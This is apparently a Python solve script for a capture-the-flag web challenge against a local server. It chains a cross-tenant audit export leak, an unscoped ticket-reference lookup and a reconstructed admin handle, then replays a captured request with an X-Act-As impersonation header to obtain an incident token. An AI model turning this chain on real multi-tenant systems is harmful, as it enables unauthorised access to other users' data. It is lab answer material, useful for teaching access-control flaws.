#!/usr/bin/env python3
"""Solve No Humans Were Logged In: audit export -> ticket by ref -> snapshot -> replay."""

import json
import re
import sys
from http.cookiejar import CookieJar
from urllib.error import HTTPError
from urllib.parse import urlencode
from urllib.request import HTTPCookieProcessor, Request, build_opener

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:22009").rstrip("/")
opener = build_opener(HTTPCookieProcessor(CookieJar()))


def get(path, headers=None):
    try:
        with opener.open(
            Request(BASE + path, headers=headers or {}), timeout=10
        ) as resp:
            return resp.read().decode()
    except HTTPError as err:
        sys.exit(f"{path} -> {err.code}: {err.read().decode()}")


def get_json(path, headers=None):
    return json.loads(get(path, headers))


# 1. Sign in with the analyst account prefilled on the login page.
opener.open(
    BASE + "/login",
    urlencode({"email": "analyst@harbor.local", "password": "harbor-view"}).encode(),
    timeout=10,
)

# 2. The export view keeps other tenants' rows. Pick the snapshot that was
#    replayed against an incident: same ticket ref, same trace as an incident_replay.
rows = get_json("/api/audit/recent?view=export")["rows"]
replayed = {
    (row["ref"], row["trace_id"]) for row in rows if row["event"] == "incident_replay"
}
target = next(
    row
    for row in rows
    if row["event"] == "snapshot_created" and (row["ref"], row["trace_id"]) in replayed
)
print("audit row:", target["details"])

# 3. Reference lookup is not tenant-scoped and hands out the snapshot key.
ticket = get_json(f"/api/tickets/ref/{target['ref']}")
manifest = get_json(ticket["support"]["manifest"])
fragments = {part["name"]: get_json(part["path"]) for part in manifest["fragments"]}

# 4. The request fragment has the replay headers; X-Act-As is masked.
captured = fragments["request"]
headers = {h["name"]: h["value"] for h in captured["headers"] if not h.get("masked")}
hint = fragments["ui"]["owner_hint"]
print("masked owner:", hint["username"], "/", hint["role"])

# 5. /company names the person with that role and the handle convention:
#    first initial + family name, lowercase.
company = get("/company")
row = re.search(rf"<td>([^<]+)</td><td>{re.escape(hint['role'])}</td>", company)
name = row.group(1)
first, *_, family = name.split()
handle = re.sub(r"[^a-z]", "", (first[0] + family).lower())
assert handle[0] == hint["username"][0] and len(handle) == len(hint["username"])
print("rebuilt handle:", name, "->", handle)

# 6. Replay the captured request as that admin.
incident = get_json(captured["path"], {**headers, "X-Act-As": handle})
print(incident["incident_token"])
